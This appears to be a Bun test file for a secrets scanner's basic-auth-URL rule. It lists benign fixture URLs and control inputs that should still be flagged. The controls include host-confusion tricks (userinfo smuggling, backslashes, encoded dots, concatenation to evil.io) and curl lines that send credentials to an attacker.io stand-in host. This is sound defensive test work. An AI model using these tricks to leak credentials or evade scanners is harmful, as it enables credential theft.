/**
 * #4909: creds.basic_auth_url must not block fixture URLs whose host is a name
 * RFC 2606 / RFC 6761 reserve and that can never resolve, nor the literal
 * documentation form user:pass@host. Every other host keeps the finding:
 * loopback and private hosts, look-alike names, and URLs a parser would send to
 * a different host than the reserved name in the text.
 *
 * URLs are assembled at runtime so this file's own added lines carry no
 * credential-shaped URL for the secrets scan.
 */
import { describe, test, expect } from "bun:test";
import { scan, exitCodeFor, redactFindingSpans } from "../lib/redact-engine";

const ID = "creds.basic_auth_url";
const LOW_ID = "creds.basic_auth_url_reserved_host";
const url = (scheme: string, userinfo: string, rest: string): string => scheme + "://" + userinfo + "@" + rest;
const fires = (text: string): boolean => scan(text, { repoVisibility: "private" }).findings.some((f) => f.id === ID);

describe("creds.basic_auth_url on reserved example hosts (#4909)", () => {
  const benign = [
    `EXTRACTION_PROXY="${url("http", "user:s3cret", "proxy.example:8080")}"`,
    `@override_settings(EXTRACTION_PROXY="${url("http", "user:s3cret", "proxy.example:8080")}")`,
    url("https", "deploy:Xk9pQ2vLm7Rt", "api.example.com/v1"),
    url("http", "user:s3cret", "svc.test"),
    url("http", "user:s3cret", "svc.test.:443"),
    url("http", "user:s3cret", "a.b.invalid"),
    url("http", "user:s3cret", "example"),
    url("http", "user:s3cret", "example.com"),
    url("http", "user:s3cret", "EXAMPLE.NET:80"),
    url("https", "user:s3cret", "Mirror.Example.Org"),
    `'${url("http", "u:hunter2", "cache.example.net:6379")}',`,
    `<${url("http", "u:hunter2", "svc.test")}>`,
    url("http", "u:hunter2", "svc.test?retry=1"),
    url("http", "user:pass", "host:port"),
    `"""Proxy URL in the form ${url("http", "user:pass", "host:port")}."""`,
    url("http", "user:pass", "host"),
    url("https", "user:pass", "host:8080/path"),
    `url = "${url("http", "u:hunter2", "svc.test")}"\nnext_line = 1`,
    `- see ${url("http", "user:pass", "host:port")}\n  indented continuation`,
    `"${url("http", "u:hunter2", "svc.test")}" + "/api"`.split(" + ")[0],
    `["${url("http", "u:hunter2", "svc.test")}", "${url("http", "u:hunter2", "a.example")}"]`,
    `HTTP_PROXY=${url("http", "user:s3cret", "proxy.example:8080")}\nNO_PROXY=localhost\n`,
    `export HTTP_PROXY=${url("http", "user:s3cret", "proxy.example:8080")}\nexport NO_PROXY=localhost`,
    `proxy: ${url("http", "user:s3cret", "proxy.example:8080")}\ntimeout: 5`,
    `Use \`${url("http", "user:pass", "host:port")}\` for the proxy.`,
    `The format is \`${url("http", "user:pass", "host:port")}\`.`,
    `{"proxy": "${url("http", "u:hunter2", "svc.test")}"}`,
    `PROXY = "${url("http", "u:hunter2", "svc.test")}"  # fake\nTIMEOUT = 5`,
    `setProxy("${url("http", "u:hunter2", "svc.test")}");`,
  ];
  for (const input of benign) {
    test(`clean: ${input}`, () => {
      const result = scan(input, { repoVisibility: "private" });
      expect(fires(input)).toBe(false);
      expect(result.findings.find((f) => f.id === LOW_ID)?.severity).toBe("LOW");
      expect(exitCodeFor({ ...result, counts: { ...result.counts, MEDIUM: 0 } })).toBe(0);
      const redacted = redactFindingSpans(input) ?? "";
      expect(redacted).toMatch(new RegExp(`<REDACTED-[^>]*${LOW_ID.replaceAll(".", "\\.")}`));
      expect(redacted).not.toMatch(/s3cret|hunter2|Xk9pQ2vLm7Rt|user:pass/);
    });
  }

  const controls = [
    url("http", "user:realpass", "example.com.evil.com"),
    url("http", "user:realpass", "evil-example.com"),
    url("http", "user:realpass", "myexample.org"),
    url("http", "user:realpass", "example.com@evil.com:8080"),
    url("http", "user:realpass", "example.com\\@evil.com"),
    url("http", "user:realpass", "example.com\\evil.com"),
    url("http", "user:realpass", 'example.com"@evil.com'),
    url("http", "user:realpass", "svc.test?x@evil.com"),
    url("http", "user:realpass", "evil.com/example.com"),
    url("http", "user:realpass", "evil.com?host=example.com"),
    url("http", "user:realpass", "evil.com#example.com"),
    url("http", "user:realpass", "example.com%2eevil.com"),
    url("http", "user:realpass", "example.com:8080.evil.com"),
    url("http", "user:realpass", "example.co"),
    url("http", "user:realpass", "example.com.au"),
    url("http", "user:realpass", "test"),
    url("http", "user:realpass", "invalid"),
    url("http", "user:realpass", "evil.testing"),
    url("http", "user:realpass", "localhost:5432"),
    url("http", "user:realpass", "app.localhost"),
    url("http", "user:realpass", "127.0.0.1:5432"),
    url("http", "user:realpass", "[::1]:5432"),
    url("http", "user:realpass", "10.0.0.5"),
    url("http", "user:realpass", "db.internal:5432"),
    url("https", "deploy:Xk9pQ2vLm7Rt", "ci.acme.io/hook"),
    url("http", "user:s3cret", "host:8080"),
    url("http", "admin:pass", "host"),
    url("http", "user:pass", "hostile.com"),
    url("http", "user:pass", "host.evil.com"),
    url("http", "user:pass", "host@evil.com"),
    url("http", "user:pass", "localhost"),
    `["${url("https", "ci:Fake9Zq", "svc.test")}","${url("https", "admin:Zx81Kq7vLm", "db.corp-internal.net")}"]`,
    `ES=${url("https", "ci:Fake9Zq", "proxy.example:8080")},${url("https", "admin:Zx81Kq7vLm", "es.corp-internal.net")}`,
    `${url("http", "user:pass", "host")};${url("HTTP", "admin:Zx81Kq7vLm", "es.corp-internal.net")}`,
    `${url("http", "u:p", "a.example")})(${url("http", "admin:Zx81Kq7vLm", "10.0.0.5")}`,
    url("http", "user:realpass", "svc.test?next=evil.com:8080"),
    url("https", "evil.com\\u:Zx81Kq7vLm", "api.example.com/x"),
    url("https", "evil.com?u:Zx81Kq7vLm", "api.example.com/x"),
    url("https", "evil.com:443?u:Zx81Kq7vLm", "api.example.com/x"),
    url("https", "evil.com#u:Zx81Kq7vLm", "api.example.com/x"),
    `"${url("https", "deploy:Zx81Kq7vLm", "api.example.com")}" + ".evil.io/x"`,
    `'${url("https", "deploy:Zx81Kq7vLm", "api.example.com")}'+suffix`,
    `"${url("https", "deploy:Zx81Kq7vLm", "api.example.com")}" ".evil.io"`,
    `"${url("https", "deploy:Zx81Kq7vLm", "svc.test")}" . ".evil.io"`,
    `"${url("https", "deploy:Zx81Kq7vLm", "svc.test")}" .. ".evil.io"`,
    `"${url("https", "deploy:Zx81Kq7vLm", "svc.test")}".concat(".evil.io")`,
    `"${url("https", "deploy:Zx81Kq7vLm", "svc.test")}\t.evil.io"`,
    `"${url("https", "deploy:Zx81Kq7vLm", "svc.test")}\tevil.io"`,
    `\`${url("https", "deploy:Zx81Kq7vLm", "svc.test")}\n.evil.io\``,
    `"${url("https", "deploy:Zx81Kq7vLm", "svc.test")}"/*c*/+rest`,
    `"${url("https", "deploy:Zx81Kq7vLm", "svc.test")}" /* c */ + rest`,
    `curl "${url("https", "u:Zx81Kq7vLm", "api.example.com")}".attacker.io/x`,
    `curl '${url("https", "u:Zx81Kq7vLm", "api.example.com")}'.attacker.io/x`,
    `curl "${url("https", "u:Zx81Kq7vLm", "api.example.com")}"$SUFFIX`,
    `"${url("https", "deploy:Zx81Kq7vLm", "svc.test")}"".evil.io"`,
    `URL = "${url("https", "deploy:Zx81Kq7vLm", "svc.test")}" \\\n    ".evil.io"`,
    `"${url("https", "deploy:Zx81Kq7vLm", "api.example.com")}".replace("example.com", "acme.io")`,
    `("${url("https", "deploy:Zx81Kq7vLm", "api.example.com")}").replace("example.com", "acme.io")`,
    `URL = ("${url("https", "deploy:Zx81Kq7vLm", "svc.test")}"\n       ".evil.io")`,
    `const u = "${url("https", "deploy:Zx81Kq7vLm", "svc.test")}"\n  + ".evil.io";`,
    `const u = "${url("https", "deploy:Zx81Kq7vLm", "svc.test")}" // base\n  + ".evil.io";`,
  ];
  for (const input of controls) {
    test(`blocks: ${input}`, () => {
      expect(fires(input)).toBe(true);
      expect(scan(input, { repoVisibility: "private" }).findings.find((f) => f.id === ID)?.severity).toBe("HIGH");
    });
  }
});
